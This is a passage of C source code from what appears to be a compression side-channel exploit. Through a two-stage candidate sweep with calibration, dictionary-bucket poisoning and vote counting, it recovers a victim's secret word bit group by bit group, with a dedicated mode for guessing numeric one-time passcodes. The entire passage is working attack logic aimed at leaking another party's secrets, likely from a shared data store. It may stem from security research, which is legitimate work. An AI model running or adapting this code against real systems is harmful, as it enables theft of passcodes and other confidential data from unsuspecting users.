  int stage1_early_exit = env_get_int("WKDM_STAGE1_EARLY_EXIT", 0, 0, 1);
  if (ctx->numeric_otp) {
    otp_min_match_votes = otp_stage1_min_match_votes(retries, decision_margin);
    LOG_INFO("OTP Stage 1 confirm gate: min_match_votes=%d/%d\n",
             otp_min_match_votes, retries);
  }
  if (stage1_early_exit) {
    LOG_WARN("Stage 1 early-exit enabled; the scan stops at the first swept match\n");
  }

  /* Stage 1 accumulates single-slot match candidates across the full scan
   * instead of locking on the first unambiguous match. Wider scans
   * (multi-group default mode or the 100 ASCII-digit groups in OTP mode)
   * produce noise groups early in the list that could previously pass
   * sweep and trigger fast-exit before the true group was tested. We
   * now keep scanning and pick the highest-vote winner at the end. */
  int stage1_best_votes = -1;
  uint32_t stage1_best_upper = 0;
  int stage1_best_bit9 = -1;

  for (int bit9 = 0; bit9 < STAGE1_BIT9_PASSES && !result->found; bit9++) {
    LOG_INFO("bit9=%d pass\n", bit9);

    uint32_t group_filler[CAL_MAX_FILLER];
    build_prefix_filler(&group_cal.counts, filler_bucket_s1, /*filler_bit9=*/!bit9, group_filler);

    for (uint32_t group_idx = 0; group_idx < group_count && !result->found; group_idx++) {
      uint32_t group = group_list[group_idx];

      uint32_t candidates[ATTACK_MULTI_K];
      uint8_t candidate_slots[ATTACK_MULTI_K];
      int candidate_count = build_stage1_group_candidates(ctx, candidates, candidate_slots, group, bit9);

      groups_tested++;
      result->stats.candidates_tested += candidate_count;

      if (env_get_int("WKDM_LOG_CLASSIFY_DELTAS_ALL", 0, 0, 1)) {
        LOG_INFO("classify_prefix probe: group=0x%X bit9=%d\n", group, bit9);
      }
      int group_res = classify_prefix(ctx, group_filler, total_packets(&group_cal.counts),
                                      candidates, candidate_count, retries,
                                      group_cal.match_delta, group_cal.nomatch_delta,
                                      decision_margin);

      if (group_res == CLASSIFY_MATCH) {
        if (ctx->numeric_otp) {
          int group_votes = classify_prefix_count(ctx, group_filler, total_packets(&group_cal.counts),
                                                  candidates, candidate_count, retries,
                                                  group_cal.match_delta, group_cal.nomatch_delta);
          LOG_INFO("Group provisional match group=0x%X bit9=%d confirm=%d/%d\n",
                   group, bit9, group_votes, retries);
        }

        LOG_INFO("Group match at group=0x%X bit9=%d; sweeping candidates...\n", group, bit9);

        /* Sweep narrow-down: replace 15 of 16 candidates with MISS-class
         * dummies at matching buckets; slot s remains real. Only the
         * correct s leaves secret's bucket poisoned with matching upper22. */
        int matched_slot_idx = -1;
        int match_count = 0;
        int matched_slot_votes = 0;
        int best_slot_idx = -1;
        int best_slot_votes = -1;
        for (int slot_idx = 0; slot_idx < candidate_count; slot_idx++) {
          uint32_t u22_slot = (group * ATTACK_MULTI_K) + (uint32_t)candidate_slots[slot_idx];
          if (ctx->numeric_otp && stage1_candidate_is_poisoned(u22_slot)) {
            /* Position holds a safe-bucket MISS dummy, not a real candidate.
             * Skip testing it; keep the dummy in the same position when
             * other slots are swept so the probe width stays constant. */
            continue;
          }
          uint32_t sweep_probe[ATTACK_MULTI_K];
          for (int j = 0; j < candidate_count; j++) {
            uint32_t u22_j = (group * ATTACK_MULTI_K) + (uint32_t)candidate_slots[j];
            int j_is_poisoned = ctx->numeric_otp && stage1_candidate_is_poisoned(u22_j);
            if (j == slot_idx) {
              sweep_probe[j] = make_stage1_probe(u22_j << 10, bit9);
            } else if (j_is_poisoned) {
              sweep_probe[j] = make_stage1_dummy(WKDM_STAGE1_OTP_DUMMY_BUCKET, bit9);
            } else {
              sweep_probe[j] = make_stage1_dummy(wk_hw_bucket(u22_j << 10), bit9);
            }
          }
          result->stats.candidates_tested++;

          int sweep_res = classify_prefix(ctx, group_filler, total_packets(&group_cal.counts),
                                          sweep_probe, candidate_count, retries,
                                          group_cal.match_delta, group_cal.nomatch_delta,
                                          decision_margin);
          if (sweep_res == CLASSIFY_MATCH) {
            int slot_votes = classify_prefix_count(ctx, group_filler, total_packets(&group_cal.counts),
                                                   sweep_probe, candidate_count, retries,
                                                   group_cal.match_delta, group_cal.nomatch_delta);
            LOG_INFO("  slot %d provisional MATCH confirm=%d/%d\n",
                     candidate_slots[slot_idx], slot_votes, retries);
            match_count++;
            matched_slot_idx = slot_idx;
            matched_slot_votes = slot_votes;
            if (slot_votes > best_slot_votes) {
              best_slot_votes = slot_votes;
              best_slot_idx = slot_idx;
            }
            LOG_INFO("  slot %d: MATCH (upper22=0x%X)\n", candidate_slots[slot_idx],
                     (group * ATTACK_MULTI_K) + (uint32_t)candidate_slots[slot_idx]);
          }
        }
        (void)matched_slot_idx;
        (void)matched_slot_votes;

        if (best_slot_idx >= 0) {
          uint32_t recovered_slot = (uint32_t)candidate_slots[best_slot_idx];
          uint32_t recovered_upper = ((group * ATTACK_MULTI_K) + recovered_slot) << 10;
          LOG_INFO("Stage 1 candidate upper22=0x%X bit9=%d slot=%d votes=%d (scan continues, %d slot matches)\n",
                   (group * ATTACK_MULTI_K) + recovered_slot, bit9,
                   recovered_slot, best_slot_votes, match_count);
          if (best_slot_votes > stage1_best_votes) {
            stage1_best_votes = best_slot_votes;
            stage1_best_upper = recovered_upper;
            stage1_best_bit9 = bit9;
          }
          if (stage1_early_exit) {
            result->found = 1;
            result->recovered_upper = stage1_best_upper;
            result->recovered_bit9 = stage1_best_bit9;
            LOG_INFO("Stage 1 early-exit winner: upper22=0x%X bit9=%d votes=%d\n",
                     stage1_best_upper >> 10, stage1_best_bit9, stage1_best_votes);
          }
        } else {
          LOG_WARN("group matched, but sweep found no individual match\n");
        }
      }

      if (groups_tested % STAGE1_PROGRESS_INTERVAL == 0) {
        double elapsed = (double)(now_ns() - stage1_start) / 1e9;
        LOG_PROGRESS("Progress: %d candidates (%.1fs, %.1f candidates/sec)\n",
                     result->stats.candidates_tested, elapsed,
                     result->stats.candidates_tested / elapsed);
      }
    }
  }

  if (!result->found && stage1_best_votes >= 0) {
    result->found = 1;
    result->recovered_upper = stage1_best_upper;
    result->recovered_bit9 = stage1_best_bit9;
    LOG_INFO("Stage 1 winner: upper22=0x%X bit9=%d votes=%d\n",
             stage1_best_upper >> 10, stage1_best_bit9, stage1_best_votes);
  }
  uint64_t total_ns = now_ns() - stage1_start;
  result->stats.calibration_s = (double)cal_ns / 1e9;
  result->stats.elapsed_s = (double)(total_ns - cal_ns) / 1e9;
  {
    int rc = result->found ? 0 : -1;
    free(group_list);
    return rc;
  }
}

static void otp_stage2_vote_scan(const attack_ctx_t *ctx, int retries,
                                 uint64_t scan_start_ns,
                                 uint32_t stage2_upper,
                                 const uint32_t *lower9_list, uint32_t lower9_count,
                                 const calibration_t *cal,
                                 const uint32_t *filler_words, int filler_len,
                                 stage2_result_t *result,
                                 uint32_t *winner_out,
                                 int *best_votes_out,
                                 int *second_best_votes_out) {
  int best_votes = -1;
  int second_best_votes = -1;
  uint32_t winner = 0;

  LOG_INFO("OTP Stage 2: vote scan over %u candidates with %d retries\n",
           lower9_count, retries);

  for (uint32_t i = 0; i < lower9_count; i++) {
    uint32_t lower = lower9_list[i];
    uint32_t candidate = stage2_upper | lower;
    int votes = classify_prefix_count(ctx, filler_words, filler_len,
                                      &candidate, 1, retries,
                                      cal->match_delta, cal->nomatch_delta);
    result->stats.candidates_tested++;
    LOG_INFO("Stage 2 OTP: candidate lower=0x%03X votes=%d/%d\n",
             lower, votes, retries);

    if (votes > best_votes) {
      second_best_votes = best_votes;
      best_votes = votes;
      winner = candidate;
    } else if (votes > second_best_votes) {
      second_best_votes = votes;
    }

    if (i % STAGE2_PROGRESS_INTERVAL == 0 && i > 0) {
      double elapsed = (double)(now_ns() - scan_start_ns) / 1e9;
      LOG_PROGRESS("Progress: %u/%u candidates (%.1fs)\n",
                   i, lower9_count, elapsed);
    }
  }

  if (best_votes < 0) best_votes = 0;
  if (second_best_votes < 0) second_best_votes = 0;

  LOG_INFO("OTP Stage 2: best lower=0x%03X votes=%d/%d second=%d/%d gap=%d\n",
           winner & 0x1FF, best_votes, retries,
           second_best_votes, retries,
           best_votes - second_best_votes);

  *winner_out = winner;
  *best_votes_out = best_votes;
  *second_best_votes_out = second_best_votes;
}

static int run_stage2_search(const attack_ctx_t *ctx, int retries, int decision_margin,
                             uint32_t stage2_upper, int stage2_bucket, int filler_bucket,
                             const calibration_t *cal, const uint32_t *filler_words,
                             int filler_len, stage2_result_t *result) {
  uint64_t stage2_start = now_ns();
  int best_votes = -1;
  uint32_t winner = 0;
  int confirm_retries = retries;
  int early_exit = env_get_int("WKDM_STAGE2_EARLY_EXIT", 1, 0, 1);
  int min_confirm_votes = decision_margin + (decision_margin == 0);

  /* Build the lower-9 candidate list. Default = full 0..511 range.
   * Numeric and charset modes restrict this to values reachable from the
   * configured 4-byte alphabet. */
  uint32_t lower9_list[STAGE2_LOWER_CANDIDATE_COUNT];
  uint32_t lower9_count = 0;
  if (ctx->numeric_otp) {
    int n = numeric_otp_lower9s(lower9_list, STAGE2_LOWER_CANDIDATE_COUNT);
    lower9_count = (uint32_t)n;
  } else if (charset_mode(ctx)) {
    lower9_count = build_charset_lower9s(ctx, lower9_list, STAGE2_LOWER_CANDIDATE_COUNT);
  } else {
    lower9_count = STAGE2_LOWER_CANDIDATE_COUNT;
    for (uint32_t i = 0; i < lower9_count; i++) lower9_list[i] = i;
  }
  {
    int max_candidates = env_get_int("WKDM_STAGE2_MAX_CANDIDATES",
                                     STAGE2_LOWER_CANDIDATE_COUNT,
                                     1,
                                     STAGE2_LOWER_CANDIDATE_COUNT);
    if ((uint32_t)max_candidates < lower9_count) lower9_count = (uint32_t)max_candidates;
  }
  if (lower9_count == 0) {
    LOG_ERROR("Stage 2 lower-9 candidate list is empty\n");
    return -1;
  }

  LOG_INFO("Stage 2: linear scan over %u candidates (upper=0x%08x bucket=%d filler_bucket=%d numeric_otp=%d charset_len=%d)\n",
           lower9_count, stage2_upper, stage2_bucket, filler_bucket,
           ctx->numeric_otp, ctx->charset_len);

  if (ctx->numeric_otp) {
    int second_best_votes = 0;
    int winner_retries = retries;

    otp_stage2_vote_scan(ctx, retries, stage2_start, stage2_upper,
                         lower9_list, lower9_count,
                         cal, filler_words, filler_len,
                         result, &winner, &best_votes, &second_best_votes);

    if (!otp_stage2_has_clear_winner(best_votes, second_best_votes)) {
      LOG_WARN("OTP Stage 2: no clear winner at %d retries (best=%d second=%d gap=%d); rescanning with %d retries\n",
               retries, best_votes, second_best_votes,
               best_votes - second_best_votes, OTP_STAGE2_RESCAN_RETRIES);
      winner_retries = OTP_STAGE2_RESCAN_RETRIES;
      otp_stage2_vote_scan(ctx, OTP_STAGE2_RESCAN_RETRIES, stage2_start, stage2_upper,
                           lower9_list, lower9_count,
                           cal, filler_words, filler_len,
                           result, &winner, &best_votes, &second_best_votes);
    }

    result->stats.elapsed_s += (double)(now_ns() - stage2_start) / 1e9;
    if (otp_stage2_has_clear_winner(best_votes, second_best_votes)) {
      result->found = 1;
      result->recovered_word = winner;
      LOG_INFO("Stage 2: FOUND lower=0x%03X (votes=%d/%d second=%d gap=%d)\n",
               winner & 0x1FF, best_votes, winner_retries,
               second_best_votes, best_votes - second_best_votes);
      return 0;
    }

    LOG_WARN("OTP Stage 2: no clear winner after %d retries (best=%d second=%d gap=%d)\n",
             winner_retries, best_votes, second_best_votes,
             best_votes - second_best_votes);
    return -1;
  }

  for (uint32_t i = 0; i < lower9_count; i++) {
    uint32_t lower = lower9_list[i];
    uint32_t candidate = stage2_upper | lower;
    int cls = classify_prefix(ctx, filler_words, filler_len,
                              &candidate, 1, retries,
                              cal->match_delta, cal->nomatch_delta,
                              decision_margin);
    result->stats.candidates_tested++;

    if (cls == CLASSIFY_MATCH) {
      /* Confirm with a full-retries vote count to guard against noise. */
      int votes = classify_prefix_count(ctx, filler_words, filler_len,
                                        &candidate, 1, confirm_retries,
                                        cal->match_delta, cal->nomatch_delta);
      LOG_INFO("Stage 2: candidate lower=0x%03X classified MATCH; confirm votes=%d/%d\n",
               lower, votes, confirm_retries);
      if (votes > best_votes) {
        best_votes = votes;
        winner = candidate;
      }
      if (early_exit && votes >= min_confirm_votes) break;
    }

    if (i % STAGE2_PROGRESS_INTERVAL == 0 && i > 0) {
      double elapsed = (double)(now_ns() - stage2_start) / 1e9;
      LOG_PROGRESS("Progress: %u/%u candidates (%.1fs)\n",
                   i, lower9_count, elapsed);
    }
  }

  result->stats.elapsed_s += (double)(now_ns() - stage2_start) / 1e9;
  if (winner != 0 && best_votes >= min_confirm_votes) {
    result->found = 1;
    result->recovered_word = winner;
    LOG_INFO("Stage 2: FOUND lower=0x%03X (confirm votes=%d/%d)\n",
             winner & 0x1FF, best_votes, confirm_retries);
    return 0;
  }
  return -1;
}

/* Stage 2: recover the lower-9 bits via linear scan.
 *
 * Page-word order: filler, probe_candidate, secret (probe is allocated
 * before victim, so probe lands at the lower page address). The probe
 * candidate plants dict[probe_bucket] = candidate; the secret is the
 * witness, scanned last. If secret's upper-22 matches the candidate,
 * secret encodes as PARTIAL (or EXACT when the full 32 bits match),
 * one chunk below the MISS baseline.
 *
 * Filler is still placed in a bucket different from secret's so its
 * MISSes don't corrupt the bit-count calibration. Spray filler headers
 * hash to bucket 3 (for 192-byte SDS_TYPE_8 SDSes), so we avoid that
 * bucket too. */
int run_stage2(const attack_ctx_t* ctx, int retries, int decision_margin, uint32_t recovered_upper,
               int recovered_bit9, stage2_result_t* result) {
  memset(result, 0, sizeof(*result));

  uint32_t stage2_upper = recovered_upper | ((uint32_t)recovered_bit9 << 9);
  int stage2_bucket = WK_HASH(stage2_upper);
  int filler_bucket = 0;
  if (filler_bucket == stage2_bucket) filler_bucket = 1;
  if (filler_bucket == 3) filler_bucket = (filler_bucket + 1) % 16;
  int filler_bit9 = !recovered_bit9;
  uint32_t filler_words[CAL_MAX_FILLER] = {0};

  uint64_t cal_start = now_ns();
  uint32_t sfx_a = STAGE2_EXACT_SUFFIX;
  uint32_t probe_a[1] = { stage2_upper | sfx_a };
  calibration_t cal_a = {0};
  uint32_t filler_a[CAL_MAX_FILLER] = {0};
  int rc_a = find_filler(ctx, probe_a, 1, filler_bucket, filler_bit9, filler_a, &cal_a);

  if (ctx->numeric_otp) {
    result->stats.calibration_s += (double)(now_ns() - cal_start) / 1e9;
    if (rc_a < 0) return -1;
    result->calibration = cal_a;
    memcpy(filler_words, filler_a, sizeof filler_words);
  } else {
    calibration_t cal_b = {0};
    uint32_t filler_b[CAL_MAX_FILLER] = {0};
    uint32_t sfx_b = STAGE2_EXACT_SUFFIX ^ 0x1FF;
    uint32_t probe_b[1] = { stage2_upper | sfx_b };
    int rc_b = find_filler(ctx, probe_b, 1, filler_bucket, filler_bit9, filler_b, &cal_b);

    result->stats.calibration_s += (double)(now_ns() - cal_start) / 1e9;
    if (rc_a < 0 && rc_b < 0) return -1;
    if (rc_a >= 0 && (rc_b < 0 || cal_a.hi <= cal_b.hi)) {
      result->calibration = cal_a;
      memcpy(filler_words, filler_a, sizeof filler_words);
    } else {
      result->calibration = cal_b;
      memcpy(filler_words, filler_b, sizeof filler_words);
    }
  }

  {
    int filler_len = total_packets(&result->calibration.counts);
    return run_stage2_search(ctx, retries, decision_margin, stage2_upper, stage2_bucket,
                             filler_bucket, &result->calibration, filler_words,
                             filler_len, result);
  }
}
